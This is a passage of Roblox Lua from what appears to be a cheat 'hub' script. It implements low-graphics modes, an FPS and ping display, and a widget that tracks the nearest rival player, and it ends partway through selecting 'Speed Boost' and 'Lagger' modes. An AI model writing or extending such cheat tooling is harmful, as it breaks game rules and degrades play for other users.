	while parent and parent ~= workspace do
	if parent:GetAttribute("_ExoticSkin") == true then return true end
	if parent:IsA("LayerCollector") or parent:IsA("GuiObject")
	or parent:IsA("GuiBase2d") then return true end
	local name = parent.Name or ""
	if name:sub(1, 4) == "Exotic" or name:sub(1, 9) == "__Exotic" or name:sub(1, 7) == "Crystal" or name:sub(1, 7) == "Eclipse"
	or name:sub(1, 4) == "ESP_" or name:sub(1, 8) == "Korblox_"
	or name == "Headless_Headless" or name == "GreenDuelsBB"
	or name == "PredictionSphere" then return true end
	parent = parent.Parent
	end
	if (toggleStates["Sky Changer"] or toggleStates["Purple Sky"]) and (object == Lighting or object:IsDescendantOf(Lighting)) then return true end
	return false
	end
	local function stopAnimations(animator)
	if animators[animator] then return end
	local char = Player.Character
	if char and animator:IsDescendantOf(char) then return end
	animators[animator] = true
	local token = generation
	local ok, connection = pcall(function()
	return animator.AnimationPlayed:Connect(function(track)
	if not active or generation ~= token then return end
	task.defer(function()
	if active and generation == token then pcall(function() track:Stop(0) end) end
	end)
	end)
	end)
	if ok then table.insert(connections, connection) end
	pcall(function()
	for _, track in ipairs(animator:GetPlayingAnimationTracks()) do
	if track.IsPlaying then
	stoppedTracks[track] = { animator = animator, time = track.TimePosition, speed = track.Speed }
	track:Stop(0)
	end
	end
	end)
	end
	local function apply(object)
	if not active or appliedOnce[object] then return end
	if isProtectedVisual(object) then return end
	appliedOnce[object] = true
	if object:IsA("Terrain") then
	change(object, "Decoration", false)
	change(object, "WaterWaveSize", 0)
	change(object, "WaterWaveSpeed", 0)
	change(object, "WaterReflectance", 0)
	change(object, "WaterTransparency", 1)
	end
	if object:IsA("BasePart") then
	change(object, "Material", Enum.Material.Plastic)
	change(object, "MaterialVariant", "")
	change(object, "Reflectance", 0)
	change(object, "CastShadow", false)
	if object:IsA("MeshPart") then
	change(object, "TextureID", "")
	change(object, "RenderFidelity", Enum.RenderFidelity.Performance)
	change(object, "DoubleSided", false)
	elseif object:IsA("PartOperation") then
	change(object, "RenderFidelity", Enum.RenderFidelity.Performance)
	end
	elseif object:IsA("SpecialMesh") then
	change(object, "TextureId", "")
	elseif object:IsA("SurfaceAppearance") then
	detached[object] = true
	change(object, "Parent", nil)
	elseif object:IsA("Decal") or object:IsA("Texture") then
	change(object, "Transparency", 1)
	change(object, "Texture", "")
	elseif object:IsA("ParticleEmitter") then
	change(object, "Enabled", false)
	change(object, "Rate", 0)
	pcall(function() object:Clear() end)
	elseif object:IsA("Trail") then
	change(object, "Enabled", false)
	pcall(function() object:Clear() end)
	elseif object:IsA("Beam") or object:IsA("Fire") or object:IsA("Smoke")
	or object:IsA("Sparkles") or object:IsA("Light") or object:IsA("PostEffect")
	or object:IsA("Clouds") then
	change(object, "Enabled", false)
	elseif object:IsA("Atmosphere") then
	change(object, "Density", 0)
	change(object, "Haze", 0)
	change(object, "Glare", 0)
	elseif object:IsA("Sky") then
	for _, face in ipairs(SKY_FACES) do
	change(object, face, "")
	end
	change(object, "StarCount", 0)
	change(object, "CelestialBodiesShown", false)
	elseif object:IsA("Shirt") then
	change(object, "ShirtTemplate", "")
	elseif object:IsA("Pants") then
	change(object, "PantsTemplate", "")
	elseif object:IsA("ShirtGraphic") then
	change(object, "Graphic", "")
	elseif object:IsA("Animator") then
	stopAnimations(object)
	end
	end
	local function applyLighting()
	if toggleStates["Sky Changer"] or toggleStates["Purple Sky"] then return end
	change(Lighting, "GlobalShadows", false)
	change(Lighting, "EnvironmentDiffuseScale", 0)
	change(Lighting, "EnvironmentSpecularScale", 0)
	change(Lighting, "FogStart", 0)
	change(Lighting, "FogEnd", 1e10)
	end
	local function stopDrain()
	if drainConn then pcall(function() drainConn:Disconnect() end); drainConn = nil end
	pending = {}
	pendingHead = 1
	end
	local function ensureDrain()
	if drainConn then return end
	local token = generation
	drainConn = RunService.Heartbeat:Connect(function()
	if not active or generation ~= token then stopDrain(); return end
	local deadline = os.clock() + 0.0005
	local processed = 0
	while pendingHead <= #pending and processed < 60 and os.clock() < deadline do
	local object = pending[pendingHead]
	pending[pendingHead] = nil
	pendingHead = pendingHead + 1
	processed = processed + 1
	if object then pcall(apply, object) end
	end
	if pendingHead > #pending then
	pending = {}
	pendingHead = 1
	local conn = drainConn
	drainConn = nil
	if conn then pcall(function() conn:Disconnect() end) end
	end
	end)
	end
	local function queueApply(object)
	if not active then return end
	pending[#pending + 1] = object
	ensureDrain()
	end
	local function stop()
	if not active then return end
	active = false
	generation = generation + 1
	if _G.__ExoticReleaseGraphics then _G.__ExoticReleaseGraphics("Anti Lag") end
	if scanCancel then scanCancel(); scanCancel = nil end
	stopDrain()
	for _, connection in ipairs(connections) do pcall(function() connection:Disconnect() end) end
	connections = {}
	for track, state in pairs(stoppedTracks) do
	pcall(function()
	if state.animator.Parent and not track.IsPlaying then
	track:Play(0, 1, state.speed)
	track.TimePosition = state.time
	end
	end)
	end
	stoppedTracks = setmetatable({}, { __mode = "k" })
	local snapshot = {}
	for object, properties in pairs(saved) do
	snapshot[#snapshot + 1] = {object, properties}
	end
	saved = setmetatable({}, { __mode = "k" })
	detached = {}
	animators = setmetatable({}, { __mode = "k" })
	appliedOnce = setmetatable({}, { __mode = "k" })
	local restoreToken = generation
	if #snapshot > 0 then
	task.spawn(function()
	for i, entry in ipairs(snapshot) do
	if generation ~= restoreToken then return end
	local owner = _G.__ExoticDerenderOwner
	if owner and owner ~= "Anti Lag" and owner ~= "Vivid Graphics" then return end
	for property, original in pairs(entry[2]) do
	pcall(function() entry[1][property] = original.value end)
	end
	if i % 80 == 0 then task.wait() end  -- SMOOTHER: yield more often on restore
	end
	end)
	end
	end
	FeaturePostToggle["Anti Lag"] = function(enabled)
	if not enabled then stop(); return end
	if active then return end
	if _G.__ExoticExclusiveGraphics then _G.__ExoticExclusiveGraphics("Anti Lag") end
	active = true
	generation = generation + 1
	local token = generation
	applyLighting()
	pcall(function() change(settings().Rendering, "QualityLevel", Enum.QualityLevel.Level01) end)
	pcall(function()
	change(UserSettings():GetService("UserGameSettings"), "SavedQualityLevel", Enum.SavedQualitySetting.QualityLevel1)
	end)
	for _, root in ipairs({ workspace, Lighting }) do
	table.insert(connections, root.DescendantAdded:Connect(function(object)
	queueApply(object)
	end))
	end
	table.insert(connections, Lighting.Changed:Connect(function(property)
	if active and (property == "GlobalShadows" or property == "EnvironmentDiffuseScale"
	or property == "EnvironmentSpecularScale" or property == "FogStart" or property == "FogEnd") then
	applyLighting()
	end
	end))
	if scanCancel then scanCancel() end
	scanCancel = _G.__ExoticWalkDescendantsBatched({ workspace, Lighting }, apply, function()
	return active and generation == token
	end)
	end
	_G.__ExoticTrackStopper(stop)
	end)()
	do
		local potatoOn = false
		local potatoConns = {}
		local potatoGen = 0
		local potatoWalkCancel = nil
		local potatoProcessed = setmetatable({}, { __mode = "k" })
		local potatoAnimatorSeen = setmetatable({}, { __mode = "k" })
		local function isProtectedVisual(obj)
			if not obj then return true end
			local myChar = Player.Character
			if myChar and obj:IsDescendantOf(myChar) and Player:GetAttribute("Stealing") == true then
				return true
			end
			local cur = obj
			for _ = 1, 12 do
				if not cur then break end
				local n = cur.Name or ""
				if string.lower(n) == "animals" then return true end
				if string.find(string.lower(n), "brainrot", 1, true) then return true end
				if string.find(n, "Crystal", 1, true) or string.find(n, "Exotic", 1, true) or string.find(n, "Eclipse", 1, true) then
					return true
				end
				cur = cur.Parent
			end
			return false
		end
		local function stripObject(obj)
			if not potatoOn or not obj or potatoProcessed[obj] then return end
			if obj:IsA("BasePart") then
				potatoProcessed[obj] = true
				if not isProtectedVisual(obj) then
					if obj.Material ~= Enum.Material.SmoothPlastic then obj.Material = Enum.Material.SmoothPlastic end
					if obj.MaterialVariant ~= "" then obj.MaterialVariant = "" end
				end
				if obj.Reflectance ~= 0 then obj.Reflectance = 0 end
				if obj.CastShadow then obj.CastShadow = false end
				local n = string.lower(obj.Name or "")
				if string.find(n, "light", 1, true) or string.find(n, "lamp", 1, true) then
					obj.LocalTransparencyModifier = 1
				end
				local p1 = obj.Parent
				local p2 = p1 and p1.Parent
				if (p1 and p1:IsA("Accessory")) or (p2 and p2:IsA("Accessory")) then
					obj.LocalTransparencyModifier = 1
				end
			elseif obj:IsA("Shirt") or obj:IsA("Pants") or obj:IsA("ShirtGraphic") or obj:IsA("BodyColors") then
				potatoProcessed[obj] = true
				obj:Destroy()
			elseif obj:IsA("FaceControls") then
				potatoProcessed[obj] = true
				obj:Destroy()
			elseif obj:IsA("Decal") or obj:IsA("Texture") or obj:IsA("SurfaceAppearance") then
				potatoProcessed[obj] = true
				if not isProtectedVisual(obj) then obj:Destroy() end
			elseif obj:IsA("SpecialMesh") then
				potatoProcessed[obj] = true
				if not isProtectedVisual(obj) and obj.TextureId ~= "" then obj.TextureId = "" end
			elseif obj:IsA("Animator") then
				if potatoAnimatorSeen[obj] then return end
				potatoAnimatorSeen[obj] = true
				potatoProcessed[obj] = true
				local model = obj:FindFirstAncestorOfClass("Model")
				if not (model and Players:GetPlayerFromCharacter(model)) then
					for _, track in ipairs(obj:GetPlayingAnimationTracks()) do
						pcall(function() track:Stop(0); track:AdjustSpeed(0) end)
					end
					local token = potatoGen
					table.insert(potatoConns, obj.AnimationPlayed:Connect(function(track)
						if potatoOn and potatoGen == token then
							pcall(function() track:Stop(0); track:AdjustSpeed(0) end)
						end
					end))
				end
			elseif obj:IsA("ParticleEmitter") or obj:IsA("Trail") or obj:IsA("Beam")
				or obj:IsA("Smoke") or obj:IsA("Fire") or obj:IsA("Sparkles") or obj:IsA("Highlight") then
				potatoProcessed[obj] = true
				obj:Destroy()
			elseif obj:IsA("Light") then
				potatoProcessed[obj] = true
				local bp = obj.Parent
				if bp and bp:IsA("BasePart") then bp.LocalTransparencyModifier = 1 end
				obj:Destroy()
			elseif obj:IsA("ImageLabel") or obj:IsA("ImageButton") then
				potatoProcessed[obj] = true
				if not obj:FindFirstAncestorOfClass("ScreenGui") and obj.Image ~= "" then
					obj.Image = ""
				end
			elseif obj:IsA("Sky") or obj:IsA("Atmosphere") or obj:IsA("Clouds") or obj:IsA("PostEffect") then
				potatoProcessed[obj] = true
				obj:Destroy()
			end
		end
		local function applyPotatoLighting()
			pcall(function()
				Lighting.GlobalShadows = false
				Lighting.EnvironmentDiffuseScale = 0
				Lighting.EnvironmentSpecularScale = 0
				Lighting.FogStart = 1e9
				Lighting.FogEnd = 1e9
				local terrain = workspace:FindFirstChildOfClass("Terrain")
				if terrain then
					terrain.Decoration = false
					terrain.WaterWaveSize = 0
					terrain.WaterWaveSpeed = 0
					terrain.WaterReflectance = 0
					terrain.WaterTransparency = 1
				end
				for _, d in ipairs(Lighting:GetDescendants()) do
					pcall(stripObject, d)
				end
			end)
			pcall(function()
				settings().Rendering.QualityLevel = Enum.QualityLevel.Level01
			end)
			pcall(function()
				settings().Rendering.MeshPartDetailLevel = Enum.MeshPartDetailLevel.Level01
			end)
			pcall(function()
				UserSettings():GetService("UserGameSettings").SavedQualityLevel = Enum.SavedQualitySetting.QualityLevel1
			end)
		end
		local function startPotatoGraphics()
			if potatoOn then return end
			if _G.__ExoticExclusiveGraphics then _G.__ExoticExclusiveGraphics("Potato Graphics") end
			potatoOn = true
			potatoGen = potatoGen + 1
			local token = potatoGen
			for _, c in ipairs(potatoConns) do pcall(function() c:Disconnect() end) end
			potatoConns = {}
			potatoProcessed = setmetatable({}, { __mode = "k" })
			potatoAnimatorSeen = setmetatable({}, { __mode = "k" })
			applyPotatoLighting()
			if potatoWalkCancel then potatoWalkCancel() end
			potatoWalkCancel = _G.__ExoticWalkDescendantsBatched({ workspace, Lighting }, stripObject, function()
				return potatoOn and potatoGen == token
			end)
			table.insert(potatoConns, workspace.DescendantAdded:Connect(function(d)
				if potatoOn then pcall(stripObject, d) end
			end))
			table.insert(potatoConns, Lighting.DescendantAdded:Connect(function(d)
				if potatoOn then pcall(stripObject, d) end
			end))
		end
		local function stopPotatoGraphics()
			potatoOn = false
			potatoGen = potatoGen + 1
			if _G.__ExoticReleaseGraphics then _G.__ExoticReleaseGraphics("Potato Graphics") end
			if potatoWalkCancel then potatoWalkCancel(); potatoWalkCancel = nil end
			for _, c in ipairs(potatoConns) do pcall(function() c:Disconnect() end) end
			potatoConns = {}
			potatoProcessed = setmetatable({}, { __mode = "k" })
			potatoAnimatorSeen = setmetatable({}, { __mode = "k" })
		end
		FeaturePostToggle["Potato Graphics"] = function(active)
			if active then startPotatoGraphics() else stopPotatoGraphics() end
		end
		_G.__ExoticTrackStopper(stopPotatoGraphics)
		_G.__ExoticStartPotatoGraphics = startPotatoGraphics
		_G.__ExoticStopPotatoGraphics = stopPotatoGraphics
	end
	do
	local currentFps, currentPing = 0, 0
	local fpsElapsed, fpsFrames = 0, 0
	local topFpsConn = nil
	_G.__ExoticCurrentFps = 0
	_G.__ExoticCurrentMs = 0
	local function safeGetPing()
	local ok, ping = pcall(function() return Player:GetNetworkPing() * 1000 end)
	if ok and type(ping) == "number" then return math.floor(ping) end
	return 0
	end
	local perfPanel = Instance.new("Frame")
	perfPanel.Name = "ExoticFpsMsPanel"
	perfPanel.Size = UDim2.fromOffset(108, 44)
	local savedPerf = _G["_ExoticHub_UI_FpsMsPos"]
	perfPanel.Position = savedPerf and UDim2.fromOffset(savedPerf.x or 12, savedPerf.y or 12)
		or UDim2.fromOffset(12, 12)
	perfPanel.BackgroundColor3 = Color3.fromRGB(8, 16, 28)
	perfPanel.BackgroundTransparency = 0.18
	perfPanel.BorderSizePixel = 0
	perfPanel.ZIndex = 850
	perfPanel.Visible = false -- removed FPS panel
	perfPanel.Active = true
	perfPanel.Parent = ScreenGui
	Instance.new("UICorner", perfPanel).CornerRadius = UDim.new(0, 10)
	local perfStroke = Instance.new("UIStroke", perfPanel)
	perfStroke.Thickness = 1.4
	perfStroke.Transparency = 0.25
	perfStroke.Color = Color3.fromRGB(56, 189, 248)
	local perfAccent = Instance.new("Frame", perfPanel)
	perfAccent.Name = "AccentBar"
	perfAccent.Size = UDim2.new(0, 3, 1, -10)
	perfAccent.Position = UDim2.new(0, 5, 0, 5)
	perfAccent.BorderSizePixel = 0
	perfAccent.BackgroundColor3 = Color3.fromRGB(56, 189, 248)
	Instance.new("UICorner", perfAccent).CornerRadius = UDim.new(1, 0)
	local fpsVal = Instance.new("TextLabel", perfPanel)
	fpsVal.Name = "FpsValue"
	fpsVal.BackgroundTransparency = 1
	fpsVal.Position = UDim2.new(0, 12, 0, 3)
	fpsVal.Size = UDim2.new(1, -16, 0, 18)
	fpsVal.Font = Enum.Font.FredokaOne
	fpsVal.TextSize = 13
	fpsVal.TextXAlignment = Enum.TextXAlignment.Left
	fpsVal.TextColor3 = Color3.fromRGB(240, 248, 255)
	fpsVal.Text = "FPS  --"
	fpsVal.ZIndex = 851
	local msVal = Instance.new("TextLabel", perfPanel)
	msVal.Name = "MsValue"
	msVal.BackgroundTransparency = 1
	msVal.Position = UDim2.new(0, 12, 0, 22)
	msVal.Size = UDim2.new(1, -16, 0, 18)
	msVal.Font = Enum.Font.FredokaOne
	msVal.TextSize = 12
	msVal.TextXAlignment = Enum.TextXAlignment.Left
	msVal.TextColor3 = Color3.fromRGB(180, 210, 235)
	msVal.Text = "MS   --"
	msVal.ZIndex = 851
	local function syncPerfTheme()
		local ac = Color3.fromRGB(56, 189, 248)
		pcall(function()
			if type(_G.__ExoticAccentColor) == "function" then
				local c = _G.__ExoticAccentColor()
				if typeof(c) == "Color3" then ac = c end
			end
		end)
		perfStroke.Color = ac
		perfAccent.BackgroundColor3 = ac
		local h, s, v = ac:ToHSV()
		perfPanel.BackgroundColor3 = Color3.fromHSV(h, math.clamp(s * 0.55, 0.2, 0.7), math.clamp(v * 0.18, 0.05, 0.22))
		fpsVal.TextColor3 = Color3.fromRGB(245, 250, 255)
		msVal.TextColor3 = ac:Lerp(Color3.fromRGB(255, 255, 255), 0.35)
	end
	syncPerfTheme()
	do
		local dragging, startPointer, startPos = false, nil, nil
		perfPanel.InputBegan:Connect(function(input)
			if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
				dragging = true
				startPointer = input.Position
				startPos = perfPanel.Position
			end
		end)
		_G.__ExoticTrackConn(UserInputService.InputChanged:Connect(function(input)
			if not dragging then return end
			if input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch then
				local d = input.Position - startPointer
				local nx = startPos.X.Offset + d.X
				local ny = startPos.Y.Offset + d.Y
				perfPanel.Position = UDim2.fromOffset(nx, ny)
			end
		end))
		_G.__ExoticTrackConn(UserInputService.InputEnded:Connect(function(input)
			if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
				if dragging then
					dragging = false
					_G["_ExoticHub_UI_FpsMsPos"] = { x = perfPanel.Position.X.Offset, y = perfPanel.Position.Y.Offset }
					pcall(saveConfig)
				end
			end
		end))
	end
	local function setPerfPanel(on)
		perfPanel.Visible = false -- FPS panel removed
	end
	_G.__ExoticSetFpsMsPanel = setPerfPanel
	FeaturePostToggle["Show FPS"] = function(active)
		toggleStates["Show FPS"] = active == true
		setPerfPanel(active)
	end
	FeatureToggles["Show FPS"] = function()
		local on = not (toggleStates["Show FPS"] == true)
		toggleStates["Show FPS"] = on
		setPerfPanel(on)
		return on
	end
	task.defer(function()
		setPerfPanel(toggleStates["Show FPS"] == true)
	end)
	local function updateTopLabel()
	if FPSLabel then FPSLabel.Text = tostring(currentFps) .. " FPS" end
	if PingLabel then PingLabel.Text = tostring(currentPing) .. " MS" end
	if StatsRightFps then StatsRightFps.Text = "FPS: " .. tostring(currentFps) end
	if StatsRightPing then StatsRightPing.Text = "PING: " .. tostring(currentPing) .. "ms" end
	if _G.__ExoticPillFpsLabel  then _G.__ExoticPillFpsLabel.Text  = "FPS" .. tostring(currentFps) end
	if _G.__ExoticPillPingLabel then _G.__ExoticPillPingLabel.Text = "PING" .. tostring(currentPing) .. "ms" end
	fpsVal.Text = "FPS  " .. tostring(currentFps)
	msVal.Text = "MS   " .. tostring(currentPing)
	_G.__ExoticCurrentFps = currentFps
	_G.__ExoticCurrentMs = currentPing
	syncPerfTheme()
	end
	if topFpsConn then return end
	fpsElapsed = 0; fpsFrames = 0
	topFpsConn = _G.__ExoticTrackConn(RunService.RenderStepped:Connect((function(dt)
	fpsFrames = fpsFrames + 1; fpsElapsed = fpsElapsed + dt
	if fpsElapsed >= 0.5 then
	currentFps = math.floor((fpsFrames / fpsElapsed) + 0.5); fpsFrames = 0; fpsElapsed = 0
	currentPing = safeGetPing()
	updateTopLabel()
	end
	end)))
	end
	do
	local enemyWidget = nil
	local enemyWidgetDragging, enemyWidgetDragStart, enemyWidgetStartPos = false, nil, nil
	local enemyWidgetPos = _G["_ExoticHub_UI_EnemyWidgetPos"] or { x = 140, y = -340 }
	_G.__ExoticGuiPositionResetters.EnemyWidget = function()
	enemyWidgetDragging = false
	enemyWidgetPos = { x = 140, y = -340 }
	_G["_ExoticHub_UI_EnemyWidgetPos"] = nil
	if enemyWidget and enemyWidget.Parent then
	enemyWidget.Position = UDim2.fromOffset(enemyWidgetPos.x, enemyWidgetPos.y)
	end
	end
	local enemyRagdollCountdown = 0
	local trackedEnemy = nil
	local trackedEnemyId = nil
	local lastEnemyRagdollState = false
	local cachedTimerLbl = nil
	local cachedEnemyHum = nil
	local lastTimerText = ""
	local lastWidgetVisible = nil
	_G.__ExoticGetVisualEnemy = function()
	if trackedEnemy and trackedEnemy.Parent == Players then return trackedEnemy end
	return nil
	end
	local function createEnemyWidget()
	if enemyWidget and enemyWidget.Parent then return enemyWidget end
	enemyWidget = Instance.new("Frame", ScreenGui)
	enemyWidget.Name = "ExoticEnemyWidget"
	enemyWidget.Size = UDim2.new(0, 140, 0, 80)
	enemyWidget.Position = UDim2.new(0, enemyWidgetPos.x, 0, enemyWidgetPos.y)
	_G.__enemyWidget = enemyWidget
	_G.__ExoticRegisterThemeRoot(enemyWidget)
	enemyWidget.BackgroundTransparency = 0.15
	enemyWidget.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
	enemyWidget.ZIndex = 600
	enemyWidget.Visible = false
	Instance.new("UICorner", enemyWidget).CornerRadius = UDim.new(0, 8)
	local stroke = Instance.new("UIStroke", enemyWidget)
	stroke.Color = Color3.fromRGB(0, 0, 0)
	stroke.Thickness = 1
	local titleLbl = Instance.new("TextLabel", enemyWidget)
	titleLbl.Name = "EWTitle"
	titleLbl.Size = UDim2.new(1, -10, 0, 14)
	titleLbl.Position = UDim2.new(0, 8, 0, 4)
	titleLbl.BackgroundTransparency = 1
	titleLbl.Text = "RIVAL"
	titleLbl.Font = Enum.Font.FredokaOne
	titleLbl.TextSize = 10
	titleLbl.TextColor3 = Color3.fromRGB(180, 180, 180)
	titleLbl.TextXAlignment = Enum.TextXAlignment.Left
	titleLbl.ZIndex = 601
	local avatarImg = Instance.new("ImageLabel", enemyWidget)
	avatarImg.Name = "EWAvatar"
	avatarImg.Size = UDim2.new(0, 44, 0, 44)
	avatarImg.Position = UDim2.new(0, 6, 0, 20)
	avatarImg.BackgroundColor3 = Color3.fromRGB(25, 25, 25)
	avatarImg.BorderSizePixel = 0
	avatarImg.Image = ""
	avatarImg.ZIndex = 601
	Instance.new("UICorner", avatarImg).CornerRadius = UDim.new(0, 6)
	local avatarStroke = Instance.new("UIStroke", avatarImg)
	avatarStroke.Color = Color3.fromRGB(180, 180, 180)
	avatarStroke.Thickness = 1
	local nameLbl = Instance.new("TextLabel", enemyWidget)
	nameLbl.Name = "EWName"
	nameLbl.Size = UDim2.new(1, -60, 0, 18)
	nameLbl.Position = UDim2.new(0, 56, 0, 22)
	nameLbl.BackgroundTransparency = 1
	nameLbl.Text = "---"
	nameLbl.Font = Enum.Font.FredokaOne
	nameLbl.TextSize = 13
	nameLbl.TextColor3 = Color3.fromRGB(180, 180, 180)
	nameLbl.TextXAlignment = Enum.TextXAlignment.Left
	nameLbl.TextScaled = false
	local timerLbl = Instance.new("TextLabel", enemyWidget)
	timerLbl.Name = "EWTimer"
	timerLbl.Size = UDim2.new(1, -60, 0, 20)
	timerLbl.Position = UDim2.new(0, 56, 0, 44)
	timerLbl.BackgroundTransparency = 1
	timerLbl.Text = ""
	timerLbl.Font = Enum.Font.FredokaOne
	timerLbl.TextSize = 16
	timerLbl.TextColor3 = Color3.fromRGB(255, 221, 0)
	timerLbl.TextXAlignment = Enum.TextXAlignment.Left
	timerLbl.ZIndex = 601
	enemyWidget.InputBegan:Connect(function(inp)
	if inp.UserInputType == Enum.UserInputType.MouseButton1 or inp.UserInputType == Enum.UserInputType.Touch then
	enemyWidgetDragging = true
	enemyWidgetDragStart = inp.Position
	enemyWidgetStartPos = enemyWidget.Position
	inp.Changed:Connect(function()
	if inp.UserInputState == Enum.UserInputState.End then
	enemyWidgetDragging = false
	enemyWidgetPos.x = enemyWidget.Position.X.Offset
	enemyWidgetPos.y = enemyWidget.Position.Y.Offset
	_G["_ExoticHub_UI_EnemyWidgetPos"] = { x = enemyWidgetPos.x, y = enemyWidgetPos.y }
	saveConfig()
	end
	end)
	end
	end)
	_G.__ExoticTrackConn(UserInputService.InputChanged:Connect((function(inp)
	if not enemyWidgetDragging then return end
	if inp.UserInputType ~= Enum.UserInputType.MouseMovement and inp.UserInputType ~= Enum.UserInputType.Touch then return end
	local delta = inp.Position - enemyWidgetDragStart
	local vs = workspace.CurrentCamera.ViewportSize
	local nx = math.clamp(enemyWidgetStartPos.X.Offset + delta.X, 0, vs.X - enemyWidget.AbsoluteSize.X)
	local ny = math.clamp(enemyWidgetStartPos.Y.Offset + delta.Y, 0, vs.Y - enemyWidget.AbsoluteSize.Y)
	enemyWidget.Position = UDim2.new(0, nx, 0, ny)
	end)))
	return enemyWidget
	end
	local function loadEnemyThumbnail(userId)
	local w = createEnemyWidget()
	local avatarImg = w:FindFirstChild("EWAvatar")
	if not avatarImg then return end
	avatarImg.Image = ""
	task.spawn(function()
	local ok, img = pcall(function()
	return Players:GetUserThumbnailAsync(userId, Enum.ThumbnailType.HeadShot, Enum.ThumbnailSize.Size48x48)
	end)
	if ok and img and avatarImg and avatarImg.Parent then
	avatarImg.Image = img
	end
	end)
	end
	local function setTrackedEnemy(player)
	if player and trackedEnemy and player.UserId == trackedEnemyId then return end
	if not player and not trackedEnemy then return end
	trackedEnemy = player
	lastEnemyRagdollState = false
	cachedEnemyHum = nil
	local w = createEnemyWidget()
	local nameLbl = w:FindFirstChild("EWName")
	cachedTimerLbl = w:FindFirstChild("EWTimer")
	if player then
	trackedEnemyId = player.UserId
	if nameLbl then nameLbl.Text = player.Name end
	if cachedTimerLbl then cachedTimerLbl.Text = ""; lastTimerText = "" end
	loadEnemyThumbnail(player.UserId)
	w.Visible = true; lastWidgetVisible = true
	else
	trackedEnemyId = nil
	if nameLbl then nameLbl.Text = "---" end
	if cachedTimerLbl then cachedTimerLbl.Text = ""; lastTimerText = "" end
	local avatarImg = w:FindFirstChild("EWAvatar")
	if avatarImg then avatarImg.Image = "" end
	w.Visible = false; lastWidgetVisible = false
	end
	end
	local function updateEnemyTimer(dt)
	if enemyRagdollCountdown > 0 then
	enemyRagdollCountdown = math.max(0, enemyRagdollCountdown - dt)
	end
	local timerLbl = cachedTimerLbl
	if not timerLbl or not timerLbl.Parent then return end
	if enemyRagdollCountdown > 0 then
	local newText = string.format("%.1fs", enemyRagdollCountdown)
	if newText ~= lastTimerText then
	timerLbl.Text = newText
	timerLbl.TextColor3 = Color3.fromRGB(255, 221, 0)
	lastTimerText = newText
	end
	elseif lastTimerText ~= "" then
	timerLbl.Text = ""
	lastTimerText = ""
	end
	end
	local ewLastScan = 0
	local ewTimerAcc = 0
	_G.__ExoticTrackConn(RunService.Heartbeat:Connect((function(dt)
	ewTimerAcc = ewTimerAcc + (dt or 0)
	if trackedEnemy and ewTimerAcc >= 0.20 then
	updateEnemyTimer(ewTimerAcc)
	ewTimerAcc = 0
	elseif not trackedEnemy and ewTimerAcc >= 0.20 then
	ewTimerAcc = 0
	end
	local now = os.clock()
	if now - ewLastScan < 0.25 then return end
	ewLastScan = now
	local myChar = Player.Character
	local myHRP = myChar and myChar:FindFirstChild("HumanoidRootPart")
	if not myHRP then return end
	local myPos = myHRP.Position
	local closest = nil
	local closestDist = math.huge
	for _, plr in ipairs(Players:GetPlayers()) do
	local character = plr ~= Player and plr.Character
	if character then
	local hrp = character:FindFirstChild("HumanoidRootPart")
	if hrp then
	local position = hrp.Position
	local dx = myPos.X - position.X
	local dy = myPos.Y - position.Y
	local dz = myPos.Z - position.Z
	local d = dx*dx + dy*dy + dz*dz
	if d < closestDist then
	closestDist = d
	closest = plr
	end
	end
	end
	end
	if closest ~= trackedEnemy then
	setTrackedEnemy(closest)
	end
	local w = enemyWidget
	if w and w.Parent then
	local shouldShow = closest ~= nil
	if shouldShow ~= lastWidgetVisible then
	w.Visible = shouldShow
	lastWidgetVisible = shouldShow
	end
	end
	if trackedEnemy then
	local nameLbl = w and w:FindFirstChild("EWName")
	if nameLbl then
	if trackedEnemy:GetAttribute("Stealing") == true then
	nameLbl.TextColor3 = Color3.fromRGB(255, 60, 60)
	else
	nameLbl.TextColor3 = Color3.fromRGB(180, 180, 180)
	end
	end
	end
	if trackedEnemy and trackedEnemy.Character then
	if not cachedEnemyHum or not cachedEnemyHum.Parent then
	cachedEnemyHum = trackedEnemy.Character:FindFirstChildOfClass("Humanoid")
	end
	if cachedEnemyHum then
	local state = cachedEnemyHum:GetState()
	local isRagdolled = (
	state == Enum.HumanoidStateType.Physics or
	state == Enum.HumanoidStateType.Ragdoll or
	state == Enum.HumanoidStateType.FallingDown
	)
	if isRagdolled and not lastEnemyRagdollState then
	enemyRagdollCountdown = 3.0
	elseif isRagdolled and enemyRagdollCountdown < 0.5 then
	enemyRagdollCountdown = 0.5
	end
	lastEnemyRagdollState = isRagdolled
	end
	end
	end)))
	_G["_ExoticHub_EnemyWidget_SaveHook"] = function()
	if enemyWidget and enemyWidget.Parent then
	enemyWidgetPos.x = enemyWidget.Position.X.Offset
	enemyWidgetPos.y = enemyWidget.Position.Y.Offset
	_G["_ExoticHub_UI_EnemyWidgetPos"] = { x = enemyWidgetPos.x, y = enemyWidgetPos.y }
	end
	end
	createEnemyWidget()
	end
	local function makeUraniumSection(parent, title)
	local section = Instance.new("Frame")
	section.Name = (title and tostring(title) or "Section") .. "SectionStub"
	section.BackgroundTransparency = 1
	section.Visible = false
	section.Parent = parent
	return section
	end
	local function makeToggle(parent, text, featureName, buildExtensionContent)
	local container = Instance.new("Frame")
	container.Name = tostring(featureName or text or "Toggle") .. "Stub"
	container.BackgroundTransparency = 1
	container.Visible = false
	container.Parent = parent
	if buildExtensionContent then
	local card = Instance.new("TextButton")
	card.Text = ""
	card.Parent = container
	local extension = Instance.new("Frame")
	extension.BackgroundTransparency = 1
	extension.Parent = container
	buildExtensionContent(extension)
	end
	return container
	end
	local function makeToggleNoKeybind(parent, text, featureName)
	local container = Instance.new("Frame")
	container.Name = tostring(featureName or text or "Toggle") .. "Stub"
	container.BackgroundTransparency = 1
	container.Visible = false
	container.Parent = parent
	return container
	end
	local function selectMode(mode)
	toggleStates["Speed Boost"] = true
	toggleStates.Lagger = mode == "Lagger"
	if toggleVisualUpdaters.Lagger then toggleVisualUpdaters.Lagger() end
	if toggleVisualUpdaters["Speed Boost"] then toggleVisualUpdaters["Speed Boost"]() end
	if _G.__refreshSpeedBoost then pcall(_G.__refreshSpeedBoost) end
	if selectedMode == mode then
	return
	end
	if _G.__ExoticResetSpeedDirection then pcall(_G.__ExoticResetSpeedDirection) end
	selectedMode = mode
	if _G._RaVeSpeedMethod == "V1" then
		laggerEnabled = (mode == "Lagger")
